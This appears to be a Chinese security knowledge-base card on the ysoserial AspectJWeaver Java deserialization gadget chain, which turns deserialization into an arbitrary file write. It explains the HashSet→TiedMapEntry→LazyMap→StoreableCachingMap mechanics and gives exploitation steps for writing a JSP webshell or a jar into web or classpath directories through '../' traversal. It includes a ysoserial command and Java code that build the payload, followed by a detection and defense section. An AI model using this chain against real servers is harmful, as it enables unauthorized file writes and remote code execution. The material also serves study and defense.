---
id: web-java-deser-aspectjweaver-hashset-lazymap-storeablecachingmap-file-write
title: ysoserial AspectJWeaver 链：HashSet→TiedMapEntry→LazyMap→SimpleCache$StoreableCachingMap.put 任意文件写，构造期须反射替换 HashSet 内部 key 避免提前落盘
type: scenario
domain: web
path: web/java/deserialization
technique: aspectjweaver-hashset-tiedmapentry-lazymap-storeablecachingmap-file-write
aliases:
- AspectJWeaver 链
- ysoserial AspectJWeaver
- SimpleCache$StoreableCachingMap 文件写 gadget
- TiedMapEntry LazyMap 写文件
- aspectjweaver 反序列化任意文件写
tags:
- java
- deserialization
- aspectj
- aspectjweaver
- storeablecachingmap
- lazy-map
- tied-map-entry
- hashset
- arbitrary-file-write
- gadget
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V783
  verified_at: '2026-11-14T20:38:46+08:00'
  notes: 已对照原文全文与唯一图片01.png核对：HashSet.readObject→HashMap.put→hash→TiedMapEntry.hashCode→getValue→LazyMap.get→StoreableCachingMap.put→writeToPath 链、ConstantTransformer 传字节、SAME_BYTES=IDEM 判断、folder+separator+key 落盘、反射替换 HashSet.map/HashMap.table/Node.key 避免 HashSet.add 提前写盘（本地实测触发两次）均与原文一致；图01为 e=TiedMapEntry("ahi.txt")->byte[7] 调试态，与构造一致。类名采用实际拼写 StoreableCachingMap（原文链图写作 StorableCachingMap，属原文笔误），正确。dedup：与应用 readObject 可控 put、Fury+PriorityQueue、CC6、CC8 均非同链，边界成立；dup-scan 无本卡 pair。原文 aspectjweaver 1.9.2 与 commons-collections 3.2.2 为 payload 依赖而非受影响版本区间，未设 affected_versions；卡内『新版 aspectjweaver 移除/限制 StoreableCachingMap』为防御边界性推断，原文未涉及，未复验。
---

## 一句话结论

当目标 classpath 同时有 `aspectjweaver` 与 `commons-collections` 时，`HashSet` 反序列化会逐个把元素 `map.put` 进内部 `HashMap`，若元素是 `TiedMapEntry(lazyMap, 文件名)`、`LazyMap` 的 factory 是持有文件内容字节的 `ConstantTransformer`、被装饰的 map 换成 AspectJ 的 `SimpleCache$StoreableCachingMap`，则 `hashCode→getValue→LazyMap.get→factory.transform→StoreableCachingMap.put→writeToPath` 会在目标机把攻击者指定的字节写到 `folder/文件名`，即**反序列化到任意文件写**；payload 构造时不能直接用 `HashSet.add`，否则本地构造阶段就会提前触发写盘，ysoserial 改用反射替换 `HashSet` 内部 `HashMap$Node.key` 来规避。

## 原理

- **触发入口**：`HashSet.readObject` 在反序列化每个元素后执行 `map.put(e, PRESENT)`；`HashSet(int)` 构造的 `map` 是 `HashMap`，所以 `HashMap.put→HashMap.hash(key)→key.hashCode()` 被调用。把元素构造成 `TiedMapEntry`，`hashCode()` 内部先调 `getValue()`，即 `map.get(key)`——`map` 是构造函数传入的 `LazyMap`。
- **LazyMap 求值与工厂**：`LazyMap.get(key)` 在 `map.containsKey(key)==false` 时调用 `factory.transform(key)` 并把结果 `map.put(key, value)`。`LazyMap.decorate(innerMap, transformer)` 把 transformer 包成 factory；用 `ConstantTransformer(文件内容字节)` 时，`transform(key)` 直接返回内容字节，与 key 无关。
- **sink**：`innerMap` 选用 `org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap`（构造器为 `(String folder, int storingTimer)` 的私有类，反射实例化）。其 `put(key, value)` 把 value 当 byte[]，若与常量 `SimpleCache.SAME_BYTES`（字符串 `IDEM`）不同则调用 `writeToPath(key, bytes)`：`fullPath = folder + File.separator + key; new FileOutputStream(fullPath).write(bytes)`。key 不规范化，可带 `../` 穿越；folder 为构造时传入的基目录（yso 默认 `.`）。
- **构造期副作用与规避**：如果按常规 `hashSet.add(tiedMapEntry)` 构造，`HashSet.add→map.put→hashCode→…→writeToPath` 会在**构造 payload 的机器上**立刻写一次文件。ysoserial 的写法是先 `map.add("foo")` 占位，再反射取 `HashSet.map`（`HashMap`）、`HashMap.table`（`Node[]`）、`Node.key`，把 key 直接替换成构造好的 `TiedMapEntry`——序列化流里留下的是 TiedMapEntry，但构造过程不经过 `put`，不会提前落盘。字段名做了兼容回退（`map/backingMap`、`table/elementData`、`Node.key/MapEntry.key`），以适配不同 JDK。
- **为什么成立**：整条链只用 JDK 集合类 + commons-collections 的 `LazyMap/TiedMapEntry/ConstantTransformer` + aspectjweaver 的 Map 实现，不依赖 `InvokerTransformer` 等常被拦截的执行类；只要这两个依赖在 classpath 且存在反序列化入口即可触发，最终效果是完全可控的任意路径文件写。

## 触发条件

- 存在可投递任意序列化字节的反序列化入口（`ObjectInputStream.readObject`、二次反序列化、RMI/JMX 等）。
- classpath 同时存在 `aspectjweaver`（提供 `SimpleCache$StoreableCachingMap`，yso 标注 1.9.2）与 `commons-collections` 3.x（提供 LazyMap/TiedMapEntry/ConstantTransformer）。
- 目标进程对目标目录有写权限；`folder` 参数与 `key` 决定落盘路径（yso 默认当前目录，可传 `../` 穿越）。
- 写入的文件之后能被加载/解析（Web 目录可执行、classpath/jar 可加载、配置/脚本可触发）才能完成从文件写到代码执行的跃迁；单纯写文件已是完整原语。

## 利用步骤

1. 确认目标依赖（`aspectjweaver`、`commons-collections`）与反序列化入口。
2. 用 ysoserial 生成：命令格式为 `<文件名>;<base64 文件内容>`，例如把 JSP/class/jar 字节 Base64 后拼接：
   `java -jar ysoserial.jar AspectJWeaver "shell.jsp;PD9waHA..." > payload.bin`
3. 或自写构造器：反射实例化 `SimpleCache$StoreableCachingMap(folder, 12)` → `LazyMap.decorate(store, new ConstantTransformer(contentBytes))` → `TiedMapEntry(lazyMap, filename)` → `HashSet(1)` 先 add 占位串 → 反射把内部 `HashMap` 的 `table` 中 `Node.key` 替换为 TiedMapEntry → `writeObject(hashSet)`。
4. 把 payload 投递到反序列化入口；目标端 `HashSet.readObject` 触发链，文件写入 `folder/filename`。
5. 将写入位置指向可执行/可加载处（Web 根目录写 JSP、`WEB-INF/classes` 写 class、`WEB-INF/lib` 写 jar、JRE `lib/ext` 写 jar），再访问或等待加载完成代码执行。

## PoC

```bash
# ysoserial 原生命令格式：文件名;base64(文件内容)
java -jar ysoserial.jar AspectJWeaver "shell.jsp;$(base64 -w0 shell.jsp)" > ajw.bin
```

```java
// 关键构造（等价于 ysoserial AspectJWeaver）
Constructor<?> ctor = Class.forName("org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap")
        .getDeclaredConstructor(String.class, int.class);
ctor.setAccessible(true);
Object store = ctor.newInstance(".", 12);                       // folder 可换成 ../.. 或 webroot
Transformer ct = new ConstantTransformer(fileContentBytes);      // 要写入的字节
Map lazyMap = LazyMap.decorate((Map) store, ct);
TiedMapEntry entry = new TiedMapEntry(lazyMap, "shell.jsp");     // key 即落盘文件名
HashSet map = new HashSet(1);
map.add("foo");                                                  // 占位，避免 add(entry) 提前写盘
// 反射：HashSet.map → HashMap.table[0] → Node.key 替换为 entry（兼容 backingMap/elementData/MapEntry.key）
```

## 变体与关联

- 触发方式变体：`PriorityQueue + TransformingComparator` 经 Fury 反序列化驱动同一 `StoreableCachingMap` sink，见 [[web-java-deser-fury-priorityqueue-aspectj-jre-jar-write-rce]]；应用自带 `readObject` 里可控 `map.put(name, bytes)` 的入口变体见 [[web-java-deserialization-app-readobject-controlled-put-aspectj-file-write]]（后者详述写入 classpath 后二次加载的执行闭环）。
- 触发器结构变体：同一 `HashSet→TiedMapEntry→LazyMap` 入口在 CC6 中用 `InvokerTransformer/ChainedTransformer` 执行命令，见 [[web-java-deser-commonscollections-cc6-hashmap-hashset-invokertransformer]]；本卡的差异是 factory 换成 `ConstantTransformer(字节)`、被装饰 map 换成 StoreableCachingMap，把命令执行换成文件写。
- 落地变体：`key` 用 `../` 穿越到 Web 目录/配置目录；folder 选 `lib/ext` 或 `WEB-INF/lib` 写 jar；也可覆盖 `META-INF/services` 等 SPI 文件触发加载。
- 边界：新版本 aspectjweaver 移除/限制 `StoreableCachingMap`、classpath 无 commons-collections、JEP 290 过滤器拦截相关类、目标目录不可写时链不成立。

## 检测与防御

- 依赖治理：移除不必要的 `aspectjweaver` 与 commons-collections 3.x；无法移除时用 JEP 290 `ObjectInputFilter` 禁止 `org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap`、`org.apache.commons.collections.*` 进入反序列化流。
- 权限：应用进程不可写自身 classpath、Web 根目录、配置目录；容器根文件系统只读；JRE 目录不可写。
- 检测：反序列化流量中出现 `SimpleCache$StoreableCachingMap`、`TiedMapEntry`、`LazyMap` 类名；进程在反序列化请求后立即写出 `.jsp/.class/.jar` 或修改配置；监控 `FileOutputStream` 打开可疑路径（含 `..`）。
